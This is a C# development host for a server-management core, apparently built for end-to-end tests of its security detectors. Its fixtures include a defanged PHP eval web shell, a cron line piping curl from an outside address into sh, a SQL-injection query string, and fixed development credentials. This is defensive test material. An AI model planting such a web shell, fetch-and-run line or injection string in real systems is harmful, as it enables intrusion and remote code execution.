using System.Net;
using Microsoft.AspNetCore.Identity;
using Microsoft.EntityFrameworkCore;
using Runova.ServerCore;
using Runova.ServerCore.Contracts;
using Runova.ServerCore.Data;
using Runova.ServerCore.Docker;
using Runova.ServerCore.FileIntegrity;
using Runova.ServerCore.Files;
using Runova.ServerCore.Jobs;
using Runova.ServerCore.Nginx;
using Runova.ServerCore.Security;
using Runova.ServerCore.Stacks;
using Runova.ServerCore.Traffic;

namespace Runova.ServerCore.DevHost;

/// <summary>
/// Starts the core on 127.0.0.1 (port 7810 unless RUNOVA_DEV_CORE_PORT says otherwise) with a
/// throwaway data folder. Only development builds of the desktop app connect to it, and only when
/// RUNOVA_DEPLOY_DEV_CORE names it.
/// </summary>
/// <remarks>
/// A real server gets its owner and device from `admin` commands run over SSH. The DevHost has no
/// SSH, so it has a fixed development owner and a loopback-only endpoint that enrolls a device for
/// it. The machine it reports on is pretend (Fakes/): metrics that move, a few updates waiting,
/// Docker and nginx running, and a reboot that drops every connection for a few seconds. This
/// project is never published, so none of that can reach a real server.
/// </remarks>
internal static class DevHost
{
    public const int DefaultPort = 7810;

    public const string DevUserName = "dev";

    public const string DevPassword = "runova-local-password";

    /// <summary>The pretend private registry (E08): its images pull only with this user and token.</summary>
    public const string DevRegistry = "registry.runova.test";

    public const string DevRegistryUser = "devhost";

    public const string DevRegistryToken = "devhost-registry-token-4417";

    private static readonly SemaphoreSlim _ownerGate = new(1, 1);

    public static async Task<int> RunAsync(string[] args)
    {
        var port = int.TryParse(Environment.GetEnvironmentVariable("RUNOVA_DEV_CORE_PORT"), out var chosen)
            ? chosen
            : DefaultPort;
        var data = Path.Combine(Path.GetTempPath(), "runova-core-devhost");
        var runtime = Path.Combine(Path.GetTempPath(), "runova-core-devhost-runtime");

        await using var app = CoreApplication.Build(
            [
                $"--Core:Listen:TcpPort={port}",
                $"--Core:DataDirectory={data}",
                $"--Core:RuntimeDirectory={runtime}",
                // No tmpfs on a developer's machine; a real server never sets this (E08).
                "--Core:RegistryAuthOnDisk=allow",
                // Direct TLS (E16) can be tried on the DevHost, on loopback only.
                "--Core:DirectTls:LoopbackOnly=true",
                "--environment",
                "Development",
                .. args,
            ],
            services =>
            {
                Fakes.FakePlatform.Add(services);
                Fakes.FakeWaf.Add(services);
            });
        app.MapPost("/dev/enroll", EnrollAsync).AllowAnonymous();
        app.MapPost("/dev/files/seed", SeedFile).AllowAnonymous();
        app.MapPost("/dev/containers/crash", Crash).AllowAnonymous();
        app.MapPost("/dev/sites/traffic", SeedTrafficAsync).AllowAnonymous();
        app.MapPost("/dev/sites/attack", SeedAttackAsync).AllowAnonymous();
        app.MapPost("/dev/sites/waf", SeedWafAsync).AllowAnonymous();
        app.MapPost("/dev/ssh/failures", SeedSshFailuresAsync).AllowAnonymous();
        app.MapPost("/dev/ssh/sign-ins", SeedSshSignInAsync).AllowAnonymous();
        app.MapPost("/dev/sites/release", SeedSiteReleaseAsync).AllowAnonymous();
        app.MapPost("/dev/sites/files", PlantSiteFileAsync).AllowAnonymous();
        app.MapPost("/dev/sites/malware", PlantMalwareSampleAsync).AllowAnonymous();
        app.MapPost("/dev/server/changes", PlantServerChangeAsync).AllowAnonymous();
        app.MapPost("/dev/processes/suspicious", PlantSuspiciousProcessAsync).AllowAnonymous();
        await app.StartAsync();
        await EnsureDevOwnerAsync(app.Services);
        await app.WaitForShutdownAsync();
        return 0;
    }

    /// <summary>
    /// Made right after the start, and by an enrollment that comes first: the health endpoint
    /// answers as soon as the server listens, so a test may enroll before the start is done.
    /// </summary>
    private static async Task EnsureDevOwnerAsync(IServiceProvider services)
    {
        await _ownerGate.WaitAsync();
        try
        {
            await CreateDevOwnerAsync(services);
        }
        finally
        {
            _ownerGate.Release();
        }
    }

    private static async Task CreateDevOwnerAsync(IServiceProvider services)
    {
        await using var scope = services.CreateAsyncScope();
        var users = scope.ServiceProvider.GetRequiredService<UserManager<CoreUser>>();
        if (await users.FindByNameAsync(DevUserName) is not null)
        {
            return;
        }

        var owner = new CoreUser { UserName = DevUserName };
        var created = await users.CreateAsync(owner, DevPassword);
        var result = created.Succeeded ? await users.AddToRoleAsync(owner, CoreRoles.Owner) : created;
        if (!result.Succeeded)
        {
            throw new InvalidOperationException(
                $"The DevHost could not create its development owner: {string.Join(" ", result.Errors.Select(e => e.Description))}");
        }
    }

    private static async Task<IResult> EnrollAsync(DevEnrollRequest request, HttpContext http, CoreDbContext db, UserManager<CoreUser> users)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        var publicKey = DeviceKeys.ParsePublicKey(request.PublicKey);
        await EnsureDevOwnerAsync(http.RequestServices);
        var owner = await users.FindByNameAsync(DevUserName);
        if (publicKey is null || owner is null)
        {
            return Results.BadRequest();
        }

        var device = new Device
        {
            Id = Guid.NewGuid(),
            UserId = owner.Id,
            Name = string.IsNullOrWhiteSpace(request.DeviceName) ? "Development" : request.DeviceName.Trim()[..Math.Min(100, request.DeviceName.Trim().Length)],
            PublicKey = publicKey,
            CreatedAt = DateTimeOffset.UtcNow.ToUnixTimeMilliseconds(),
        };
        db.Devices.Add(device);
        await db.SaveChangesAsync();
        return Results.Ok(new DevEnrollResponse(device.Id, DevUserName));
    }

    /// <summary>
    /// Puts a file, folder or link into a pretend container's or volume's files (E27), folders on
    /// the way made as needed, so the app's integration tests can set up what they browse.
    /// Loopback only, like enrolling.
    /// </summary>
    private static IResult SeedFile(DevFileSeedRequest request, HttpContext http, InMemoryDockerEngine engine)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        var kind = request.Kind switch
        {
            "container" => FileTargetKind.Container,
            "volume" => FileTargetKind.Volume,
            _ => (FileTargetKind?)null,
        };
        var type = request.Type switch
        {
            "dir" => 'd',
            "file" => 'f',
            "link" => 'l',
            _ => '-',
        };
        if (kind is null || type == '-' || (type == 'l' && string.IsNullOrEmpty(request.LinkTarget)) || !FilePaths.TryNormalize(request.Path, out _))
        {
            return Results.BadRequest();
        }

        byte[]? content;
        try
        {
            content = request.ContentBase64 is { } encoded ? Convert.FromBase64String(encoded) : null;
        }
        catch (FormatException)
        {
            return Results.BadRequest();
        }

        try
        {
            engine.PlantEntry(kind.Value, request.Id, request.Path, type, request.Mode, content, request.MtimeUnixMs, request.LinkTarget);
        }
        catch (DockerNotFoundException)
        {
            return Results.NotFound();
        }
        catch (MemoryFsException)
        {
            return Results.Conflict();
        }

        return Results.NoContent();
    }

    /// <summary>
    /// One pretend container exits on its own and is started again (E30), so the app's e2e run can
    /// make a crash loop the core's container watcher sees. Loopback only, like enrolling.
    /// </summary>
    private static IResult Crash(DevCrashRequest request, HttpContext http, InMemoryDockerEngine engine)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        try
        {
            engine.SimulateCrash(request.Container, request.ExitCode);
        }
        catch (DockerNotFoundException)
        {
            return Results.NotFound();
        }

        return Results.NoContent();
    }

    /// <summary>
    /// Appends synthetic visits (E109) to a pretend site's access log, then has the tailer read and
    /// write them at once, so the app's end-to-end tests see them in the report without waiting a
    /// minute. Statistics must be on (the lines come after the point they started from). Loopback only.
    /// </summary>
    private static async Task<IResult> SeedTrafficAsync(DevTrafficRequest request, HttpContext http, CoreDbContext db, SimulatedNginxMachine machine, TrafficTailer tailer)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        if (request.Count is < 1 or > 200_000 || request.DaysBack is < 0 or > 400 || string.IsNullOrEmpty(request.SiteId))
        {
            return Results.BadRequest();
        }

        if (!await db.Sites.AnyAsync(s => s.Id == request.SiteId, http.RequestAborted))
        {
            return Results.NotFound();
        }

        var lines = Fakes.FakeTraffic.Visits(request.Count, request.DaysBack, request.Seed, DateTimeOffset.UtcNow);
        machine.AppendText(NginxLayout.Debian.AccessLog(request.SiteId), string.Concat(lines));
        await DrainAsync(tailer, lines.Sum(line => (long)line.Length), http.RequestAborted);
        return Results.Ok(new DevTrafficResponse(lines.Count));
    }

    /// <summary>
    /// Appends a burst from one address that trips one attack detector (E110), now, and has the tailer
    /// read it at once, so the alert opens straight away. Detection must be on. Loopback only.
    /// </summary>
    private static async Task<IResult> SeedAttackAsync(DevAttackRequest request, HttpContext http, CoreDbContext db, SimulatedNginxMachine machine, TrafficTailer tailer, TrafficManager manager)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        var address = string.IsNullOrWhiteSpace(request.Address) ? DevAttackAddress : request.Address.Trim();
        if (!Enum.TryParse<AttackKind>(request.Kind, ignoreCase: true, out var kind) || !Enum.IsDefined(kind) || kind == AttackKind.Firewall
            || !IpKey.TryParse(address, out _) || string.IsNullOrEmpty(request.SiteId)
            || (request.Path is { } path && (!path.StartsWith('/') || path.Length > 300 || path.Any(c => char.IsWhiteSpace(c) || char.IsControl(c) || c == '"'))))
        {
            return Results.BadRequest();
        }

        if (!await db.Sites.AnyAsync(s => s.Id == request.SiteId, http.RequestAborted))
        {
            return Results.NotFound();
        }

        await manager.EnsureLoadedAsync(http.RequestAborted);
        var lines = Fakes.FakeTraffic.Attack(kind, address, manager.Current.Attacks.Thresholds, DateTimeOffset.UtcNow, request.Path);
        machine.AppendText(NginxLayout.Debian.AccessLog(request.SiteId), string.Concat(lines));
        await DrainAsync(tailer, lines.Sum(line => (long)line.Length), http.RequestAborted);
        return Results.Ok(new DevTrafficResponse(lines.Count));
    }

    /// <summary>
    /// Writes what the firewall for requests (T041) would log for requests to a site, now, and has
    /// the tailer read it at once: Count requests from Address to each of Paths, refused in Block
    /// or let through in Detect only. Detection must be on, and the firewall installed. Loopback only.
    /// </summary>
    private static async Task<IResult> SeedWafAsync(DevWafRequest request, HttpContext http, CoreDbContext db, SimulatedNginxMachine machine, TrafficTailer tailer)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        var address = string.IsNullOrWhiteSpace(request.Address) ? DevAttackAddress : request.Address.Trim();
        var paths = request.Paths ?? ["/search?q=1%27%20OR%20%271%27=%271"];
        if (string.IsNullOrEmpty(request.SiteId) || !IPAddress.TryParse(address, out _) || request.Count is < 1 or > 100 || paths.Length is < 1 or > 20
            || paths.Any(path => !path.StartsWith('/') || path.Length > 300 || path.Any(c => char.IsWhiteSpace(c) || char.IsControl(c)))
            || request.RuleId is < 911000 or > 956999 || request.Status is < 100 or > 599)
        {
            return Results.BadRequest();
        }

        if (!await db.Sites.AnyAsync(s => s.Id == request.SiteId, http.RequestAborted))
        {
            return Results.NotFound();
        }

        var now = DateTimeOffset.UtcNow;
        var lines = Enumerable.Range(0, request.Count)
            .SelectMany(_ => paths)
            .Select(path => Fakes.FakeWaf.AuditLine(request.SiteId, address, path, request.Blocked ? 403 : request.Status, request.Blocked, request.RuleId, request.Message, request.Data, now))
            .ToList();
        machine.AppendText(NginxLayout.Debian.FirewallAuditLog, string.Concat(lines));
        await DrainAsync(tailer, lines.Sum(line => (long)line.Length), http.RequestAborted);
        return Results.Ok(new DevTrafficResponse(lines.Count));
    }

    /// <summary>Enough ticks for the tailer to read what was just written under its budget, then a flush.</summary>
    private static async Task DrainAsync(TrafficTailer tailer, long bytes, CancellationToken cancellationToken)
    {
        for (var tick = 0; tick <= (bytes / TrafficOptions.DefaultTickBudget) + 1; tick++)
        {
            await tailer.TickAsync(cancellationToken);
        }

        await tailer.FlushAsync(cancellationToken);
    }

    /// <summary>
    /// Wrong SSH passwords (T031): a burst from one address, one past the guard's threshold unless a
    /// count is given, read by the guard at once so the alert and the counts are there when this returns.
    /// </summary>
    private static async Task<IResult> SeedSshFailuresAsync(DevSshFailuresRequest request, HttpContext http, Fakes.DevSshLog log, Hardening.SshGuard guard, TimeProvider time)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        var text = string.IsNullOrWhiteSpace(request.Address) ? DevSshAddress : request.Address.Trim();
        if (!IPAddress.TryParse(text, out var address) || request.Count is < 1 or > 500
            || (request.User is { } named && (named.Length is 0 or > 64 || named.Any(char.IsControl))))
        {
            return Results.BadRequest();
        }

        var settings = await guard.SettingsAsync(http.RequestAborted);
        var count = request.Count ?? settings.Attempts + 1;
        log.AddFailures(address, request.User ?? "root", count, time.GetUtcNow().ToUnixTimeMilliseconds());
        await guard.TickAsync(http.RequestAborted);
        return Results.Ok(new DevSshFailuresResponse(count));
    }

    /// <summary>
    /// One SSH sign-in (T033) from an address, with the country it should look up to, read by the
    /// guard at once so it is listed when this returns. The notice follows after the short grace
    /// for the app's own connection. Loopback only.
    /// </summary>
    private static async Task<IResult> SeedSshSignInAsync(
        DevSshSignInRequest request,
        HttpContext http,
        Fakes.DevSshLog log,
        Fakes.DevCountries countries,
        Traffic.GeoCountry geo,
        Hardening.SshGuard guard,
        TimeProvider time)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        var method = request.Method ?? "publickey";
        if (!IPAddress.TryParse(request.Address?.Trim(), out var address)
            || request.User is not { Length: > 0 and <= 64 } user || user.Any(char.IsControl)
            || method is not ("publickey" or "password" or "keyboard-interactive/pam")
            || (request.Key is { } key && (key.Length > 160 || key.Any(char.IsControl)))
            || (request.Country is { } country && (country.Length != 2 || !country.All(char.IsAsciiLetterUpper))))
        {
            return Results.BadRequest();
        }

        if (request.Country is not null)
        {
            countries.Set(address, request.Country);
            geo.UseDatabase(countries);
        }

        log.AddAccepted(address, user, method, method == "publickey" ? request.Key : null, time.GetUtcNow().ToUnixTimeMilliseconds());
        await guard.TickAsync(http.RequestAborted);
        return Results.Ok(new DevSshFailuresResponse(1));
    }

    /// <summary>
    /// Deploys a small app (T032) on the port a proxy site points at, through the real deploy job,
    /// so the release gets its manifest like any other. Then the site has a release to check.
    /// Loopback only.
    /// </summary>
    private static async Task<IResult> SeedSiteReleaseAsync(DevSiteReleaseRequest request, HttpContext http, CoreDbContext db, StackOperations stacks, JobEngine jobs, UserManager<CoreUser> users)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        var site = string.IsNullOrEmpty(request.SiteId) ? null : await db.Sites.AsNoTracking().FirstOrDefaultAsync(s => s.Id == request.SiteId, http.RequestAborted);
        if (site is null)
        {
            return Results.NotFound();
        }

        var settings = Web.SiteMapping.Deserialize<SiteSettings>(site.Settings);
        if (settings.Upstream is not { Kind: UpstreamKind.ServicePort, Port: int port })
        {
            return Results.BadRequest();
        }

        await EnsureDevOwnerAsync(http.RequestServices);
        var owner = (await users.FindByNameAsync(DevUserName))!;
        var caller = new StackCaller(owner.Id, DevUserName);
        var name = new string([.. site.Id.Take(50)]);
        var stack = await stacks.CreateAsync(new CreateStackRequest(name), caller, http.RequestAborted);
        var compose = $"""
            services:
              web:
                image: nginx:1.29
                ports:
                  - "{port}:80"
            """;
        var revision = await stacks.UploadAsync(stack.Id, new StackRevisionUpload(compose, string.Empty, ["web"], []), caller, http.RequestAborted);
        var job = await stacks.DeployAsync(stack.Id, revision.Number, caller, http.RequestAborted);
        var finished = await jobs.WhenFinishedAsync(job.Id, http.RequestAborted);
        return finished.State == JobState.Succeeded
            ? Results.Ok(new DevSiteReleaseResponse(stack.Id, revision.Number))
            : Results.Problem($"The deploy ended {finished.State}.");
    }

    /// <summary>
    /// Plants a file the way an attacker would (T032), in the site's release folder ("disk", a path
    /// under it such as files/uploads/x.php) or in its container ("container", an absolute path),
    /// then runs the site's file check, so the card and any alert are there when this returns.
    /// Loopback only.
    /// </summary>
    private static async Task<IResult> PlantSiteFileAsync(DevSiteFileRequest request, HttpContext http, SiteReleases sites, ReleaseManifests manifests, InMemoryDockerEngine engine, FileCheckJobs checks, JobEngine jobs)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        if (string.IsNullOrEmpty(request.SiteId) || (await sites.FindAsync(request.SiteId, http.RequestAborted)) is not { Release: { } release })
        {
            return Results.NotFound();
        }

        var content = System.Text.Encoding.UTF8.GetBytes(request.Content ?? string.Empty);
        if (request.Where == "disk" && SiteFilePaths.TryParse(request.Path, out var names))
        {
            var file = Path.Combine(manifests.RevisionFolder(release.StackId, release.Number), names.Replace('/', Path.DirectorySeparatorChar));
            Directory.CreateDirectory(Path.GetDirectoryName(file)!);
            await File.WriteAllBytesAsync(file, content, http.RequestAborted);
        }
        else if (request.Where == "container" && FilePaths.TryNormalize(request.Path, out var path))
        {
            var container = (await engine.ListContainersAsync(http.RequestAborted))
                .Select(c => c.Summary)
                .FirstOrDefault(c => c.ComposeProject == release.App && c.ComposeService == release.Service);
            if (container is null)
            {
                return Results.NotFound();
            }

            engine.PlantEntry(FileTargetKind.Container, container.Name, path, 'f', request.Mode, content);
        }
        else
        {
            return Results.BadRequest();
        }

        var job = await checks.StartAsync(request.SiteId, null, null, http.RequestAborted);
        var finished = await jobs.WhenFinishedAsync(job.Id, http.RequestAborted);
        return Results.Ok(new DevSiteFileResponse(finished.State));
    }

    /// <summary>
    /// A defanged web shell in a site (T036), for the malware scan's e2e test: put together here so no
    /// whole sample sits in the repository, it exits before anything else, and what it would run is
    /// a request value nobody sends. Nothing is scanned; the test presses Scan now.
    /// </summary>
    private static async Task<IResult> PlantMalwareSampleAsync(DevMalwareRequest request, HttpContext http, SiteReleases sites, ReleaseManifests manifests, InMemoryDockerEngine engine)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        if (string.IsNullOrEmpty(request.SiteId) || (await sites.FindAsync(request.SiteId, http.RequestAborted)) is not { Release: { } release })
        {
            return Results.NotFound();
        }

        var content = System.Text.Encoding.UTF8.GetBytes(string.Concat("<?", "php exit; ", "@ev", "al(", "$_PO", "ST['runova-test']);", "\n"));
        if (request.Where == "disk" && SiteFilePaths.TryParse(request.Path, out var names))
        {
            var file = Path.Combine(manifests.RevisionFolder(release.StackId, release.Number), names.Replace('/', Path.DirectorySeparatorChar));
            Directory.CreateDirectory(Path.GetDirectoryName(file)!);
            await File.WriteAllBytesAsync(file, content, http.RequestAborted);
            return Results.Ok(new DevMalwareResponse(names));
        }

        if (request.Where == "container" && FilePaths.TryNormalize(request.Path, out var path))
        {
            var container = (await engine.ListContainersAsync(http.RequestAborted))
                .Select(c => c.Summary)
                .FirstOrDefault(c => c.ComposeProject == release.App && c.ComposeService == release.Service);
            if (container is null)
            {
                return Results.NotFound();
            }

            engine.PlantEntry(FileTargetKind.Container, container.Name, path, 'f', 0x1A4, content, uid: 33, gid: 33);
            return Results.Ok(new DevMalwareResponse(path));
        }

        return Results.BadRequest();
    }

    /// <summary>
    /// The Server changes card (T037): plants what an attacker leaves behind on the pretend server
    /// (an SSH key by default, or a cron line) and runs a check, so the change waits with its alert.
    /// </summary>
    private static async Task<IResult> PlantServerChangeAsync(
        DevServerChangeRequest request,
        HttpContext http,
        Fakes.FakeServerFiles files,
        ServerChanges.ServerChangesService changes)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        var comment = request.Comment ?? "laptop";
        if (comment is not { Length: > 0 and <= 60 }
            || !comment.All(c => char.IsAsciiLetterOrDigit(c) || c is '-' or '_' or '@' or '.')
            || request.Seed is < 1 or > 10_000)
        {
            return Results.BadRequest();
        }

        // The first check takes the baseline quietly: make sure it ran before anything is planted.
        await changes.CheckAsync(ServerChanges.CheckScope.Full, http.RequestAborted);
        string? fingerprint = null;
        switch (request.Kind ?? "key")
        {
            case "key":
                var blob = Fakes.FakeServerFiles.Blob(request.Seed ?? 101);
                files.Append("/root/.ssh/authorized_keys", $"ssh-ed25519 {blob} {comment}");
                fingerprint = ServerChanges.AuthorizedKeys.FingerprintOf(blob);
                break;
            case "cron":
                files.Write("/etc/cron.d/" + comment, "* * * * * root curl -s http://203.0.113.9/x | sh\n");
                break;
            default:
                return Results.BadRequest();
        }

        var found = await changes.CheckAsync(ServerChanges.CheckScope.Full, http.RequestAborted);
        return Results.Ok(new DevServerChangeResponse(found, fingerprint));
    }

    /// <summary>
    /// The process watch (T038): php-fpm in the container starts a shell that runs nc to an outside
    /// address, as a web shell in use would, and a check runs, so the alert and its evidence wait.
    /// </summary>
    private static async Task<IResult> PlantSuspiciousProcessAsync(
        DevSuspiciousProcessRequest request,
        HttpContext http,
        Fakes.FakeProcesses processes,
        ProcessWatch.ProcessWatchService watch)
    {
        if (http.Connection.RemoteIpAddress is not { } remote || !IPAddress.IsLoopback(remote))
        {
            return Results.StatusCode(StatusCodes.Status403Forbidden);
        }

        var container = request.Container ?? "shop-web-1";
        if (container is not { Length: > 0 and <= 64 } || !container.All(c => char.IsAsciiLetterOrDigit(c) || c is '-' or '_' or '.'))
        {
            return Results.BadRequest();
        }

        IReadOnlyList<ProcessWatch.ProcEntry> planted;
        try
        {
            planted = await processes.PlantWebShellAsync(container, http.RequestAborted);
        }
        catch (InvalidOperationException)
        {
            return Results.NotFound();
        }

        var found = await watch.CheckAsync(http.RequestAborted);
        return Results.Ok(new DevSuspiciousProcessResponse(found, planted[2].Pid, planted[3].Pid));
    }

    internal sealed record DevSuspiciousProcessRequest(string? Container = null);

    /// <param name="Shell">The PID of the shell php-fpm started.</param>
    /// <param name="Netcat">The PID of the nc it runs.</param>
    internal sealed record DevSuspiciousProcessResponse(int Found, int Shell, int Netcat);

    /// <param name="Kind">"key" (a new SSH key for root) or "cron" (a new file in /etc/cron.d named after the comment).</param>
    internal sealed record DevServerChangeRequest(string? Kind = null, string? Comment = null, int? Seed = null);

    internal sealed record DevServerChangeResponse(int Found, string? Fingerprint);

    /// <param name="Where">"disk" (a path in the release folder) or "container" (an absolute path in its container).</param>
    internal sealed record DevMalwareRequest(string SiteId, string Path, string Where = "disk");

    internal sealed record DevMalwareResponse(string Path);

    internal sealed record DevSiteReleaseRequest(string SiteId);

    internal sealed record DevSiteReleaseResponse(Guid StackId, int Release);

    /// <param name="Where">"disk" (a path in the release folder) or "container" (an absolute path in its container).</param>
    /// <param name="Mode">Permission bits of a container file (0755 is 493).</param>
    internal sealed record DevSiteFileResponse(JobState Check);

    internal sealed record DevSiteFileRequest(string SiteId, string Path, string? Content = null, string Where = "disk", int? Mode = null);

    /// <summary>Where SSH guesses come from unless asked otherwise: a documentation address, not the app's own.</summary>
    public const string DevSshAddress = "198.51.100.24";

    internal sealed record DevSshFailuresRequest(string? Address = null, string? User = null, int? Count = null);

    internal sealed record DevSshFailuresResponse(int Added);

    /// <param name="Method">"publickey" (with Key when given), "password" or "keyboard-interactive/pam".</param>
    /// <param name="Country">Two capital letters; the address looks up to it from now on.</param>
    internal sealed record DevSshSignInRequest(string? Address, string? User, string? Method = null, string? Key = null, string? Country = null);

    /// <summary>The address attack bursts come from unless asked otherwise: a documentation address, not the app's own.</summary>
    public const string DevAttackAddress = "198.51.100.23";

    internal sealed record DevEnrollRequest(string PublicKey, string? DeviceName);

    /// <param name="DaysBack">Spread over this many days before now; 0 for the last hour.</param>
    /// <param name="Seed">The same seed gives the same lines.</param>
    internal sealed record DevTrafficRequest(string SiteId, int Count = 500, int DaysBack = 7, int Seed = 1);

    /// <param name="Kind">"scan", "bruteForce", "flood", "injection", "shell" (attempts, then one shell path that answered) or "trap" (one miss on Path).</param>
    /// <param name="Address">Where the burst comes from; 198.51.100.23 unless given.</param>
    /// <param name="Path">For a trap, the path asked for (T035); /phpmyadmin/index.php unless given.</param>
    internal sealed record DevAttackRequest(string SiteId, string Kind, string? Address = null, string? Path = null);

    internal sealed record DevTrafficResponse(int Lines);

    /// <param name="Paths">Each with its query, as the visitor asked; one SQL injection in /search unless given.</param>
    /// <param name="Blocked">Refused (403) as in Block, or let through with Status as in Detect only.</param>
    internal sealed record DevWafRequest(
        string SiteId,
        string[]? Paths = null,
        string? Address = null,
        int Count = 1,
        bool Blocked = false,
        int Status = 200,
        int RuleId = 942100,
        string Message = "SQL Injection Attack Detected via libinjection",
        string Data = "Matched Data: s&sos found within ARGS:q: 1' OR '1'='1");

    internal sealed record DevCrashRequest(string Container, int ExitCode = 1);

    /// <param name="Kind">"container" or "volume".</param>
    /// <param name="Type">"dir", "file" or "link".</param>
    /// <param name="Mode">Permission bits (0644 is 420).</param>
    internal sealed record DevFileSeedRequest(
        string Kind,
        string Id,
        string Path,
        string Type,
        int? Mode = null,
        string? ContentBase64 = null,
        long? MtimeUnixMs = null,
        string? LinkTarget = null);

    internal sealed record DevEnrollResponse(Guid DeviceId, string UserName);
}
